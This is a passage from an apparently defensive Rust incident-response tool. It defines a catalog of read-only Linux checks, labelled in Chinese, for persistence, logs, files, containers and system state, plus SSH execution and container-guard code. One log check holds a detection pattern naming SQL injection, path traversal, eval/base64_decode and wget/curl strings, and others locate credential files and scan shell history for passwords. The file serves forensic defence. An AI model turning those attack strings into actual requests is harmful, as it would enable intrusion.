        "cat /etc/inetd.conf 2>/dev/null; ls -l /etc/xinetd.d 2>/dev/null; cat /etc/xinetd.d/* 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-supervisor",
        Persistence,
        "进程守护配置",
        "查看 supervisor 等守护工具托管的程序。",
        "ls -l /etc/supervisor/conf.d /etc/supervisord.d 2>/dev/null; cat /etc/supervisor/conf.d/*.conf /etc/supervisord.d/*.ini 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "persistence-pam",
        Persistence,
        "PAM 认证规则与变更",
        "检查直接放行认证的 pam_permit 规则并查看配置、模块文件属性；需结合完整认证链核实。",
        PAM_AUTH_RULES
    )
    .self_checked()
    .with_timeout(60)
    .flagging(command_findings::collection_finding),
    portable!(
        "persistence-command-wrapper",
        Persistence,
        "排查命令包装器",
        "检查 /usr/local/bin 中调用系统程序并过滤输出的脚本；只读核对，不执行或删除。",
        COMMAND_WRAPPERS
    )
    .self_checked()
    .flagging(command_findings::collection_finding),
    portable!(
        "persistence-alias",
        Persistence,
        "命令别名与函数",
        "别名和函数可以劫持常用命令的行为。",
        "grep -rnE '^[[:space:]]*(alias|function)[[:space:]]' /etc/profile /etc/profile.d /etc/bash.bashrc /etc/bashrc /root/.bashrc /home/*/.bashrc 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "log-ssh-accepted",
        Logs,
        "SSH 登录成功记录",
        "提取认证日志中成功登录的来源与方式。",
        "grep -hE 'Accepted (password|publickey|keyboard)' /var/log/auth.log /var/log/secure 2>/dev/null | tail -n 300 || journalctl -u sshd -u ssh -n 500 --no-pager 2>/dev/null | grep Accepted | tail -n 300"
    )
    .flagging(command_findings::accepted_login),
    portable!(
        "log-ssh-failed",
        Logs,
        "登录爆破来源排名",
        "统计失败登录的来源地址，按次数排序。",
        "grep -hE 'Failed password|Invalid user' /var/log/auth.log /var/log/secure 2>/dev/null | awk '{for (i = 1; i <= NF; i++) if ($i == \"from\") print $(i + 1)}' | sort | uniq -c | sort -nr | head -n 50"
    )
    .flagging(command_findings::frequent_source),
    portable!(
        "log-account-change",
        Logs,
        "账号变更日志",
        "查找新增账号、改口令、加组的日志痕迹。",
        "grep -hE 'useradd|usermod|groupadd|gpasswd|password changed|new user|new group' /var/log/auth.log /var/log/secure 2>/dev/null | tail -n 200"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "log-tamper",
        Logs,
        "日志被清理迹象",
        "列出大小为零的日志和登录记录文件状态。",
        "ls -l /var/log/wtmp /var/log/btmp /var/log/lastlog /var/run/utmp 2>/dev/null; echo '--- 空日志文件 ---'; find /var/log -type f -size 0 -exec ls -ld -- {} + 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::emptied_log),
    portable!(
        "log-journal",
        Logs,
        "日志占用与启动记录",
        "查看日志总量与可用的启动记录范围。",
        "journalctl --disk-usage 2>/dev/null; journalctl --list-boots --no-pager 2>/dev/null | tail -n 20; echo '--- 日志目录 ---'; du -sh /var/log 2>/dev/null"
    )
    .with_timeout(60)
    .flagging(command_findings::compromise_marker),
    portable!(
        "log-web-location",
        Logs,
        "Web 日志位置",
        "定位 Web 服务日志文件及其大小。",
        "ls -l /var/log/nginx /var/log/apache2 /var/log/httpd /usr/local/nginx/logs /usr/local/apache2/logs 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::emptied_log),
    portable!(
        "log-web-suspicious",
        Logs,
        "Web 日志可疑请求",
        "在访问日志里筛选注入、遍历和命令执行特征。",
        "grep -hiE '(union[[:space:]]+select|\\.\\./|%2e%2e|eval\\(|base64_decode|/bin/sh|wget |curl )' /var/log/nginx/*access*.log /var/log/apache2/*access*.log /var/log/httpd/*access*.log 2>/dev/null | tail -n 200"
    )
    .with_timeout(60)
    .flagging(command_findings::any_hit),
    portable!(
        "log-cron-exec",
        Logs,
        "计划任务执行记录",
        "确认定时任务实际被执行的时间与内容。",
        "grep -hE 'CRON|cron' /var/log/syslog /var/log/cron /var/log/messages 2>/dev/null | tail -n 200 || journalctl -t CRON -n 200 --no-pager 2>/dev/null"
    )
    .flagging(command_findings::remote_execution_hint),
    portable!(
        "log-boot-history",
        Logs,
        "开机与运行时间",
        "查看本次启动时间和历史启动记录。",
        "who -b 2>/dev/null; uptime -s 2>/dev/null; echo '--- 历史 ---'; last -x -n 50 2>/dev/null | head -n 50"
    )
    .flagging(command_findings::boot_event),
    portable!(
        "log-audit",
        Logs,
        "审计日志",
        "读取审计子系统记录的登录与执行事件。",
        "command -v ausearch >/dev/null 2>&1 && ausearch -ts today -m USER_LOGIN,USER_AUTH,EXECVE 2>/dev/null | tail -n 200 || tail -n 200 /var/log/audit/audit.log 2>/dev/null || echo '审计日志不可用'"
    )
    .with_timeout(60)
    .flagging(command_findings::audit_failure),
    portable!(
        "log-rotate",
        Logs,
        "日志轮转配置",
        "确认日志保留策略，判断证据可追溯的时间范围。",
        "cat /etc/logrotate.conf 2>/dev/null | head -n 60; echo '--- 轮转配置 ---'; ls -l /etc/logrotate.d 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::short_log_retention),
    portable!(
        "log-shell-history",
        Logs,
        "命令历史文件",
        "检查常见历史文件中的口令、下载执行与清理记录线索；只显示位置和特征，不展示原文。",
        SHELL_HISTORY_OBSERVATIONS
    )
    .self_checked()
    .with_timeout(60)
    .flagging(command_findings::collection_finding),
    portable!(
        "file-recent-modified",
        Files,
        "近一天改动的文件",
        "在配置、家目录和站点目录里找最近改动。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /etc /root /home /var/www /usr/local /opt -xdev -type f -mtime -1 -exec ls -ld -- {} + 2>/dev/null | head -n 400"
    )
    .with_timeout(60)
    .flagging(command_findings::planted_file),
    portable!(
        "file-temp-listing",
        Files,
        "临时目录清单",
        "完整列出临时目录内容，含权限与时间。",
        "ls -la /tmp /var/tmp /dev/shm 2>/dev/null | head -n 300"
    )
    .flagging(command_findings::planted_file),
    portable!(
        "file-etc-changed",
        Files,
        "配置目录近期变更",
        "列出 /etc 下最近七天被改动的文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /etc -xdev -type f -mtime -7 -exec ls -ld -- {} + 2>/dev/null | head -n 300"
    )
    .with_timeout(60)
    .flagging(command_findings::planted_file),
    portable!(
        "file-webshell-hint",
        Files,
        "站点可疑代码特征",
        "检查请求输入或解码结果进入执行函数的单行特征；返回位置供人工核查，不执行代码。",
        WEB_CODE_OBSERVATIONS
    )
    .self_checked()
    .with_timeout(60)
    .flagging(command_findings::collection_finding),
    portable!(
        "file-web-recent",
        Files,
        "站点近期新增文件",
        "列出站点目录中最近七天出现的文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /var/www /usr/share/nginx /srv/www /home/*/public_html -xdev -type f -mtime -7 -exec ls -ld -- {} + 2>/dev/null | head -n 300"
    )
    .with_timeout(60)
    .flagging(command_findings::any_hit),
    portable!(
        "file-symlink",
        Files,
        "可疑软链接",
        "列出常见目录下的软链接及其指向。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /etc /root /home /tmp /var/tmp -xdev -type l -exec ls -ld -- {} + 2>/dev/null | head -n 300"
    )
    .flagging(command_findings::sensitive_symlink),
    portable!(
        "file-odd-name",
        Files,
        "异常文件名",
        "查找含空格或多重点号的文件名，常用于伪装。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /tmp /var/tmp /dev/shm /home /root -xdev \\( -name '* *' -o -name '.. *' -o -name '...*' \\) -exec ls -ld -- {} + 2>/dev/null | head -n 200"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "file-binary-changed",
        Files,
        "系统命令近期改动",
        "检查系统命令目录中最近改动的文件。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /bin /sbin /usr/bin /usr/sbin /usr/local/bin /usr/local/sbin -xdev -type f -mtime -30 -exec ls -ld -- {} + 2>/dev/null | head -n 200"
    )
    .with_timeout(60)
    .flagging(command_findings::any_hit),
    portable!(
        "file-dev-anomaly",
        Files,
        "设备目录中的普通文件",
        "/dev 下出现普通文件通常不正常。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /dev -xdev -type f -exec ls -ld -- {} + 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::any_hit),
    portable!(
        "file-home-listing",
        Files,
        "家目录清单",
        "列出 root 与各用户家目录的内容。",
        "ls -la /root 2>/dev/null | head -n 200; echo '--- 用户家目录 ---'; ls -la /home/* 2>/dev/null | head -n 300"
    )
    .flagging(command_findings::shared_writable_directory),
    portable!(
        "file-credential",
        Files,
        "凭据与站点备份文件",
        "列出凭据文件属性，补查常见站点内的备份与数据库导出；不读取内容，不代表已通过网站暴露。",
        CREDENTIAL_FILE_OBSERVATIONS
    )
    .self_checked()
    .with_timeout(60)
    .flagging(command_findings::credential_file_finding),
    portable!(
        "file-disk-usage",
        Files,
        "目录占用排行",
        "按占用空间排列一级目录，定位异常增长。",
        "du -x -h -d 1 / 2>/dev/null | sort -hr | head -n 40 || du -x -h --max-depth=1 / 2>/dev/null | sort -hr | head -n 40"
    )
    .with_timeout(60)
    .flagging(command_findings::compromise_marker),
    portable!(
        "container-all",
        Containers,
        "全部容器",
        "包含已退出的容器，便于回溯短暂运行过的实例。",
        "docker ps -a --no-trunc 2>/dev/null || podman ps -a --no-trunc 2>/dev/null || echo 'docker/podman 不可用'"
    )
    .flagging(command_findings::container_workload),
    portable!(
        "container-self",
        Containers,
        "当前主机是否在容器内",
        "判断这次连接进入的是宿主机还是容器。",
        "ls -l /.dockerenv /run/.containerenv 2>/dev/null; echo '--- 控制组 ---'; cat /proc/1/cgroup 2>/dev/null | head -n 20; echo '--- 虚拟化 ---'; systemd-detect-virt 2>/dev/null"
    )
    .flagging(command_findings::inside_container),
    portable!(
        "container-privileged",
        Containers,
        "特权容器检查",
        "列出以特权模式或共享宿主命名空间运行的容器。",
        "docker ps -q 2>/dev/null | while read -r c; do docker inspect --format '{{.Name}} privileged={{.HostConfig.Privileged}} pid={{.HostConfig.PidMode}} net={{.HostConfig.NetworkMode}}' \"$c\" 2>/dev/null; done | head -n 100"
    )
    .with_timeout(60)
    .flagging(command_findings::container_privilege),
    portable!(
        "container-mounts",
        Containers,
        "容器挂载的宿主目录",
        "检查容器是否挂载了宿主机敏感目录。",
        "docker ps -q 2>/dev/null | while read -r c; do docker inspect --format '{{.Name}}{{range .Mounts}} {{.Source}}:{{.Destination}}{{end}}' \"$c\" 2>/dev/null; done | head -n 100"
    )
    .with_timeout(60)
    .flagging(command_findings::host_mount),
    portable!(
        "container-network",
        Containers,
        "容器网络与端口",
        "列出容器网络和对外映射的端口。",
        "docker network ls 2>/dev/null; echo '--- 端口映射 ---'; docker ps --format '{{.Names}} {{.Ports}}' 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::exposed_container_port),
    portable!(
        "container-volumes",
        Containers,
        "容器数据卷",
        "列出本地数据卷。",
        "docker volume ls 2>/dev/null | head -n 100; echo '--- podman ---'; podman volume ls 2>/dev/null | head -n 50"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "container-runtime",
        Containers,
        "容器运行时信息",
        "收集运行时版本、存储驱动和安全选项。",
        "docker info 2>/dev/null | head -n 100 || podman info 2>/dev/null | head -n 100 || echo '容器运行时不可用'"
    )
    .flagging(command_findings::runtime_warning),
    portable!(
        "container-compose",
        Containers,
        "编排文件位置",
        "查找 compose 编排文件，了解服务组成。",
        "command -v find >/dev/null 2>&1 || { echo 'find 不可用，本项未执行'; exit 0; }; find /root /home /opt /srv /etc -maxdepth 4 \\( -name 'docker-compose*.yml' -o -name 'docker-compose*.yaml' -o -name 'compose.yml' -o -name 'compose.yaml' \\) -exec ls -ld -- {} + 2>/dev/null | head -n 100"
    )
    .with_timeout(60)
    .flagging(command_findings::compromise_marker),
    portable!(
        "container-orchestrator",
        Containers,
        "编排平台负载",
        "列出 Kubernetes 或 containerd 中运行的负载。",
        "command -v kubectl >/dev/null 2>&1 && kubectl get pods -A 2>/dev/null | head -n 200 || crictl ps 2>/dev/null | head -n 100 || echo '编排平台工具不可用'"
    )
    .with_timeout(60)
    .flagging(command_findings::unhealthy_workload),
    portable!(
        "container-daemon",
        Containers,
        "容器守护进程配置",
        "检查守护进程配置与可访问容器接口的账号。",
        "cat /etc/docker/daemon.json 2>/dev/null; echo '--- 接口权限 ---'; ls -l /var/run/docker.sock 2>/dev/null; getent group docker 2>/dev/null"
    )
    .flagging(command_findings::container_daemon_risk),
    portable!(
        "system-time",
        System,
        "时间与时钟同步",
        "确认系统时间和时区，日志比对前必须先核对。",
        "date 2>/dev/null; echo '--- 时区 ---'; timedatectl 2>/dev/null || cat /etc/timezone 2>/dev/null; echo '--- 时钟同步 ---'; chronyc sources 2>/dev/null || ntpq -p 2>/dev/null || echo '未发现时钟同步客户端'"
    )
    .flagging(command_findings::unsynchronised_clock),
    portable!(
        "system-identity",
        System,
        "主机标识",
        "收集主机名与机器标识。",
        "hostname 2>/dev/null; hostnamectl 2>/dev/null | head -n 20; cat /etc/hostname /etc/machine-id 2>/dev/null"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "system-env",
        System,
        "环境变量",
        "查看当前会话与全局环境变量。",
        "env 2>/dev/null | sort | head -n 200; echo '--- 全局配置 ---'; cat /etc/environment 2>/dev/null"
    )
    .flagging(command_findings::injected_environment),
    portable!(
        "system-security-params",
        System,
        "安全内核参数",
        "检查地址随机化、内核指针保护等加固开关。",
        "sysctl -a 2>/dev/null | grep -E 'randomize_va_space|kptr_restrict|dmesg_restrict|yama|suid_dumpable|protected_' | head -n 60 || echo 'sysctl 不可用'"
    )
    .flagging(command_findings::weak_hardening),
    portable!(
        "system-limits",
        System,
        "资源限制",
        "查看进程与文件句柄的限制配置。",
        "ulimit -a 2>/dev/null; echo '--- 限制配置 ---'; grep -vE '^[[:space:]]*(#|$)' /etc/security/limits.conf 2>/dev/null | head -n 100"
    )
    .flagging(command_findings::core_dump_enabled),
    portable!(
        "system-disk",
        System,
        "磁盘与分区",
        "列出块设备、分区和交换空间。",
        "lsblk -o NAME,SIZE,TYPE,FSTYPE,MOUNTPOINT 2>/dev/null || cat /proc/partitions 2>/dev/null; echo '--- 交换空间 ---'; cat /proc/swaps 2>/dev/null"
    )
    .flagging(command_findings::high_utilisation),
    portable!(
        "system-hardware",
        System,
        "处理器与内存",
        "收集处理器型号、核心数和内存明细。",
        "lscpu 2>/dev/null | head -n 40 || head -n 40 /proc/cpuinfo 2>/dev/null; echo '--- 内存 ---'; head -n 20 /proc/meminfo 2>/dev/null"
    )
    .flagging(command_findings::compromise_marker),
    portable!(
        "system-mac",
        System,
        "强制访问控制状态",
        "确认 SELinux 或 AppArmor 是否启用。",
        "sestatus 2>/dev/null || getenforce 2>/dev/null; echo '--- AppArmor ---'; aa-status 2>/dev/null | head -n 40 || cat /sys/kernel/security/apparmor/profiles 2>/dev/null | head -n 40 || echo '未检测到强制访问控制框架'"
    )
    .flagging(command_findings::disabled_mac),
    portable!(
        "system-boot",
        System,
        "启动参数与默认目标",
        "查看内核启动参数与默认启动目标。",
        "cat /proc/cmdline 2>/dev/null; echo '--- 默认目标 ---'; systemctl get-default 2>/dev/null || runlevel 2>/dev/null; echo '--- 引导目录 ---'; ls -l /boot 2>/dev/null | head -n 50"
    )
    .flagging(command_findings::risky_boot_parameter),
    portable!(
        "system-load",
        System,
        "负载与运行时间",
        "查看系统负载与最近的资源波动。",
        "uptime 2>/dev/null; cat /proc/loadavg 2>/dev/null; echo '--- 资源采样 ---'; vmstat 1 2 2>/dev/null | tail -n 3"
    )
    .flagging(command_findings::high_load),
    portable!(
        "system-kernel-integrity",
        System,
        "内核状态与 eBPF",
        "查看内核污染标记和已加载的 eBPF 程序。",
        "cat /proc/sys/kernel/tainted 2>/dev/null; echo '--- eBPF ---'; bpftool prog show 2>/dev/null | head -n 60 || echo 'bpftool 不可用'"
    )
    .flagging(command_findings::tainted_kernel),
    portable!(
        "system-virtualization",
        System,
        "虚拟化与云环境",
        "判断运行在物理机、虚拟机还是云主机上。",
        "systemd-detect-virt 2>/dev/null; cat /sys/class/dmi/id/product_name /sys/class/dmi/id/sys_vendor 2>/dev/null; echo '--- 云元数据接口 ---'; ls -l /sys/class/dmi/id 2>/dev/null | head -n 20"
    )
    .flagging(command_findings::inside_container),
    CommandDefinition::adapted(
        "system-packages",
        CommandCategory::System,
        "已安装软件包",
        "按当前发行版列出安装的软件包。",
        FamilyCommands {
            default: "dpkg -l 2>/dev/null | head -n 500 || rpm -qa 2>/dev/null | sort | head -n 500 || apk info -v 2>/dev/null | sort | head -n 500 || echo '未识别包管理器'",
            debian: Some("dpkg -l 2>/dev/null | head -n 500"),
            redhat: Some("rpm -qa 2>/dev/null | sort | head -n 500"),
            alpine: Some("apk info -v 2>/dev/null | sort | head -n 500"),
        },
    )
    .with_timeout(60)
    .flagging(command_findings::offensive_tool_package),
    CommandDefinition::adapted(
        "system-package-recent",
        CommandCategory::System,
        "最近安装的软件包",
        "按安装时间倒序，查看临时装上的工具。",
        FamilyCommands {
            default: "rpm -qa --last 2>/dev/null | head -n 100 || grep -hE ' install | upgrade ' /var/log/dpkg.log 2>/dev/null | tail -n 200 || tail -n 200 /var/log/apk.log 2>/dev/null || echo '无安装记录'",
            debian: Some("grep -hE ' install | upgrade ' /var/log/dpkg.log 2>/dev/null | tail -n 200 || echo '无安装记录'"),
            redhat: Some("rpm -qa --last 2>/dev/null | head -n 100"),
            alpine: Some("tail -n 200 /var/log/apk.log 2>/dev/null || echo '无安装记录'"),
        },
    )
    .with_timeout(60)
    .flagging(command_findings::offensive_tool_package),
    CommandDefinition::adapted(
        "system-updates",
        CommandCategory::System,
        "待更新与补丁状态",
        "只做模拟查询，不改动系统，用于判断补丁缺口。",
        FamilyCommands {
            default: "apt-get -s upgrade 2>/dev/null | tail -n 40 || yum check-update 2>/dev/null | head -n 100 || dnf check-update 2>/dev/null | head -n 100 || apk version -l '<' 2>/dev/null | head -n 100 || echo '未识别包管理器'",
            debian: Some("apt-get -s upgrade 2>/dev/null | tail -n 40"),
            redhat: Some("yum check-update 2>/dev/null | head -n 100 || dnf check-update 2>/dev/null | head -n 100"),
            alpine: Some("apk version -l '<' 2>/dev/null | head -n 100"),
        },
    )
    .with_timeout(60)
    .flagging(command_findings::pending_security_update),
    CommandDefinition::adapted(
        "file-package-verify",
        CommandCategory::Files,
        "软件包文件完整性",
        "比对系统命令与安装包记录，发现被替换的文件。",
        FamilyCommands {
            default: "rpm -Va --nomtime --nomode 2>/dev/null | head -n 300 || debsums -c 2>/dev/null | head -n 200 || echo '完整性校验工具不可用'",
            debian: Some("command -v debsums >/dev/null 2>&1 && debsums -c 2>/dev/null | head -n 200 || echo 'debsums 未安装'"),
            redhat: Some("rpm -Va --nomtime --nomode 2>/dev/null | head -n 300"),
            alpine: Some("apk audit --system 2>/dev/null | head -n 200 || echo 'apk audit 不可用'"),
        },
    )
    .with_timeout(60)
    .flagging(command_findings::any_hit),
    CommandDefinition::adapted(
        "persistence-user-services",
        CommandCategory::Persistence,
        "自启服务明细",
        "只列出处于启用状态的服务，比全量列表更聚焦。",
        FamilyCommands {
            default: "systemctl list-unit-files --type=service --state=enabled --no-pager 2>/dev/null | head -n 200 || rc-status -a 2>/dev/null | head -n 200 || ls -l /etc/rc*.d 2>/dev/null | head -n 200",
            debian: Some("systemctl list-unit-files --type=service --state=enabled --no-pager 2>/dev/null | head -n 200"),
            redhat: Some("systemctl list-unit-files --type=service --state=enabled --no-pager 2>/dev/null | head -n 200 || chkconfig --list 2>/dev/null | head -n 200"),
            alpine: Some("rc-update show 2>/dev/null | head -n 200 || rc-status -a 2>/dev/null | head -n 200"),
        },
    )
    .flagging(command_findings::service_anomaly),
];

/// The closed, read-only catalog every frontend runs from.
pub fn shipped_catalog() -> Vec<CommandCatalogEntry> {
    CATALOG.iter().map(|definition| definition.entry).collect()
}

/// Display-only links for the Linux guides. Executing a check still requires
/// the current catalog's opaque handle, never a guide label or a command id.
pub fn investigation_step(id: &str) -> Option<&'static str> {
    Some(match id {
        "process-tree" => "ancestry",
        "process-exe-path" => "images",
        "network-process-map" => "sockets",
        "log-ssh-accepted" => "signins",
        "account-authorized-keys" => "keys",
        "account-privileged-groups" => "privileges",
        "persistence-recent-units" => "units",
        "persistence-shell" => "profiles",
        "persistence-pam" => "authentication",
        "persistence-cron" => "schedules",
        "persistence-timers" => "timers",
        "log-cron-exec" => "executions",
        "process-high-cpu" => "load",
        "file-webshell-hint" => "scripts",
        "file-web-recent" => "changes",
        "log-web-suspicious" => "requests",
        _ => return None,
    })
}

#[derive(Clone, Copy, Debug, Eq, PartialEq, Serialize, Deserialize)]
#[serde(rename_all = "kebab-case")]
pub enum CommandResultKind {
    Success,
    Empty,
    NonZero,
    Timeout,
    MissingCommand,
    PermissionDenied,
    UnknownExit,
}

#[derive(Clone, Debug, Eq, PartialEq, Serialize, Deserialize)]
pub struct CommandExecutionReceipt {
    pub command_id: String,
    pub title: String,
    pub output: String,
    /// Zero-based indexes of output lines that look abnormal, ascending.
    #[serde(default)]
    pub finding_lines: Vec<u32>,
    /// Why those lines were marked, written for the operator.
    #[serde(default)]
    pub finding_reason: Option<String>,
    pub exit_code: Option<i32>,
    pub duration_ms: u64,
    pub timed_out: bool,
    pub kind: CommandResultKind,
    pub success: bool,
    pub message: String,
    pub truncated: bool,
    pub history_id: Option<String>,
    pub history_warning: Option<String>,
}

#[derive(Clone, Debug)]
pub struct CommandWorkbenchService {
    ssh: SshService,
    target: Arc<TargetContext>,
    history: CommandHistoryRepository,
}

impl CommandWorkbenchService {
    pub fn new(
        ssh: SshService,
        target: Arc<TargetContext>,
        history: CommandHistoryRepository,
    ) -> Self {
        Self {
            ssh,
            target,
            history,
        }
    }

    pub fn catalog(&self) -> Vec<CommandCatalogEntry> {
        shipped_catalog()
    }

    pub async fn detect_system(&self, session: &BoundSshSession) -> CoreResult<SystemFamily> {
        self.target.validate(session.target())?;
        let output = self
            .ssh
            .execute_bound(session, SYSTEM_PROBE.to_owned(), DETECTION_TIMEOUT)
            .await?;
        self.target.validate(session.target())?;
        resolve_system_probe(&output)
    }

    /// Which distribution family a container is, asked inside the container.
    ///
    /// Never the host's answer. An Alpine container on an Ubuntu host is the
    /// ordinary case, and picking the Debian form of a command for a busybox
    /// userland does not fail loudly — it produces empty output and exit zero,
    /// which reads as "nothing found".
    pub async fn detect_container_system(
        &self,
        session: &BoundSshSession,
        container: &ContainerIdentity,
    ) -> CoreResult<SystemFamily> {
        self.target.validate(session.target())?;
        let output = self
            .ssh
            .execute_bound(
                session,
                container_command(container, SYSTEM_PROBE),
                Duration::from_secs(20),
            )
            .await?;
        self.target.validate(session.target())?;
        resolve_system_probe(&output)
    }

    /// Run one catalog command inside a container rather than on the host.
    ///
    /// The command text is the catalog's own, chosen for the family detected
    /// *inside* the container, and wrapped in a preamble that refuses when the
    /// programs it needs are not there. Without that preamble the interesting
    /// cases return nothing and succeed: `ps -eo ...` with the flags this
    /// catalog uses prints an empty page and exits zero on busybox, and an
    /// empty page is what "no suspicious processes" looks like.
    pub async fn execute_in_container(
        &self,
        session: &BoundSshSession,
        command_id: &str,
        family: SystemFamily,
        container: &ContainerIdentity,
    ) -> CoreResult<CommandExecutionReceipt> {
        self.target.validate(session.target())?;
        let definition = lookup(command_id)?;
        let inner = guarded_container_command(&definition, family);
        let where_it_ran = format!("container:{}", container.short_id());
        self.run_prepared(
            session,
            definition,
            container_command(container, &inner),
            Some(&where_it_ran),
        )
        .await
    }

    /// Which distribution family a pod's container is, asked inside it.
    ///
    /// Same reason as the container probe: the node's answer says nothing
    /// about the image the pod is running.
    pub async fn detect_pod_system(
        &self,
        session: &BoundSshSession,
        pod: &KubernetesExecTarget,
    ) -> CoreResult<SystemFamily> {
        self.target.validate(session.target())?;
        let output = self
            .ssh
            .execute_bound(
                session,
                pod.exec_command(SYSTEM_PROBE),
                Duration::from_secs(30),
            )
            .await?;
        self.target.validate(session.target())?;
        resolve_system_probe(&output)
    }

    /// Run one catalogue command inside a pod's container.
    ///
    /// The same guard the Docker path uses, for the same reason: a pod's image
    /// is usually thinner than a host, and a check whose program is absent
    /// must say so rather than return the empty page that means "clean".
    pub async fn execute_in_pod(
        &self,
        session: &BoundSshSession,
        command_id: &str,
        family: SystemFamily,
        pod: &KubernetesExecTarget,
    ) -> CoreResult<CommandExecutionReceipt> {
        self.target.validate(session.target())?;
        let definition = lookup(command_id)?;
        let inner = guarded_container_command(&definition, family);
        let where_it_ran = format!("pod:{}/{}", pod.namespace(), pod.pod());
        self.run_prepared(
            session,
            definition,
            pod.exec_command(&inner),
            Some(&where_it_ran),
        )
        .await
    }

    pub async fn execute(
        &self,
        session: &BoundSshSession,
        command_id: &str,
        family: SystemFamily,
    ) -> CoreResult<CommandExecutionReceipt> {
        self.target.validate(session.target())?;
        let definition = lookup(command_id)?;
        let command = definition.command_for(family).to_owned();
        self.run_prepared(session, definition, command, None).await
    }

    async fn run_prepared(
        &self,
        session: &BoundSshSession,
        definition: CommandDefinition,
        command: String,
        // Where it ran, when that was not the target itself.
        ran_in: Option<&str>,
    ) -> CoreResult<CommandExecutionReceipt> {
        let output = self
            .ssh
            .execute_bound(
                session,
                command.clone(),
                Duration::from_secs(definition.entry.timeout_seconds),
            )
            .await?;
        self.target.validate(session.target())?;

        let (bounded_output, truncated) = truncate_utf8_bytes(&output.output);
        let (kind, success, message) = classify(&output, &bounded_output);
        let history = self.history.add(AddCommandHistory {
            // The fixed shell program and its potentially sensitive output are
            // execution-only values. Portable history keeps a non-executable
            // producer identity naming the catalog entry, plus a bounded
            // classification summary.
            command: catalog_history_command(definition.entry.id),
            title: definition.entry.title.to_owned(),
            output: command_history_summary(kind, output.exit_code, truncated),
            exit_code: output.exit_code,
            target: session.target().identity.clone(),
            // Where it ran is part of what happened. A finding from inside a
            // container and the same finding on the host mean different
            // things, and the history is read later by someone who was not
            // watching.
            source: match ran_in {
                None => HISTORY_SOURCE.to_owned(),
                Some(place) => format!("{HISTORY_SOURCE}/{place}"),
            },
        });
        let (history_id, history_warning) = match history {
            Ok(record) => (Some(record.id), None),
            Err(error) => (None, Some(format!("命令已执行，但历史保存失败：{error}"))),
        };

        Ok(CommandExecutionReceipt {
            command_id: definition.entry.id.to_owned(),
            title: definition.entry.title.to_owned(),
            finding_lines: command_findings::finding_lines(&bounded_output, definition.abnormal),
            finding_reason: definition
                .abnormal
                .and_then(command_findings::reason_for)
                .map(str::to_owned),
            output: bounded_output,
            exit_code: output.exit_code,
            duration_ms: output.duration_ms,
            timed_out: output.timed_out,
            kind,
            success,
            message,
            truncated,
            history_id,
            history_warning,
        })
    }
}

/// Shell words that open a command position without naming a program.
///
/// Everything else found in a command position is treated as a program and
/// checked for. Over-guarding a program that is present costs one `command -v`
/// and changes nothing; under-guarding one that is absent is the bug.
const SHELL_WORDS: &[&str] = &[
    "for", "do", "done", "if", "then", "elif", "else", "fi", "while", "until", "case", "esac",
    "in", "function", "select", "time", "exec", "echo", "printf", "exit", "return", "break",
    "continue", "shift", "command", "test", "true", "false", "cd", "set", "unset", "export",
    "local", "readonly", "eval", "read", "wait", "trap", "umask", "alias", "source", "then", ".",
    ":",
];

/// The command, refusing rather than answering emptily.
///
/// Every program the command needs is checked first, and a missing one ends
/// the run with a sentence saying so. The alternative is what the catalog does
/// today on a busybox userland: `ps -eo pid,ppid,user,stat,pcpu,pmem,lstart,
/// args --sort=-pcpu 2>/dev/null | head` prints nothing and exits zero, and
/// nothing is exactly what "this container is clean" looks like.
fn guarded_container_command(definition: &CommandDefinition, family: SystemFamily) -> String {
    let command = definition.command_for(family);
    // The bounded collectors check their tools themselves. The legacy lexical
    // guard cannot distinguish their shell functions and AWK from executables.
    if definition.checks_tools {
        return command.to_owned();
    }
    let needed = container_programs_used(command);
    if needed.is_empty() {
        return command.to_owned();
    }
    let mut guard = String::new();
    for program in needed {
        guard.push_str(&format!(
            "command -v {program} >/dev/null 2>&1 || {{ echo '容器里没有 {program}，本项未执行'; exit 0; }}; ",
        ));
    }
    guard.push_str(command);
    guard
}

/// Every program a command string tries to run.
///
/// Read out of the command rather than matched against a list of programs
/// thought likely to be missing. That list was tried: it did not have
/// `rc-status`, so the Alpine form of the enabled-services check ran, failed,
/// had its error swallowed by its own `2>/dev/null`, and produced an empty
/// page with exit 1 — which is precisely the answer the guard exists to
/// prevent. A list of "things that might be absent" is never finished; the
/// command itself always says what it needs.
///
/// A command position is the start, or whatever follows `;`, `|`, `||`, `&&`
/// or a newline. The first word there is a program unless it is shell syntax.
/// Checking one that is present costs nothing, so over-guarding is free and
/// under-guarding is the bug.
fn container_programs_used(command: &str) -> Vec<String> {
    let mut found: Vec<String> = Vec::new();
    for fragment in command_positions(command) {
        let Some(word) = fragment.split_whitespace().next() else {
            continue;
        };
        if !is_program_word(word) || found.iter().any(|seen| seen == word) {
            continue;
        }
        // A command that already checks for itself is left alone; a second
        // check would print the refusal twice.
        if command.contains(&format!("command -v {word} ")) {
            continue;
        }
        found.push(word.to_owned());
    }
    found
}

/// Splits a command into the places a program name can appear.
fn command_positions(command: &str) -> Vec<&str> {
    let mut positions = Vec::new();
    let mut rest = command;
    positions.push(rest);
    while let Some(index) = rest.find(['|', ';', '&', '\n']) {
        // Step past the whole operator, however many characters it is.
        let mut after = index + 1;
        let bytes = rest.as_bytes();
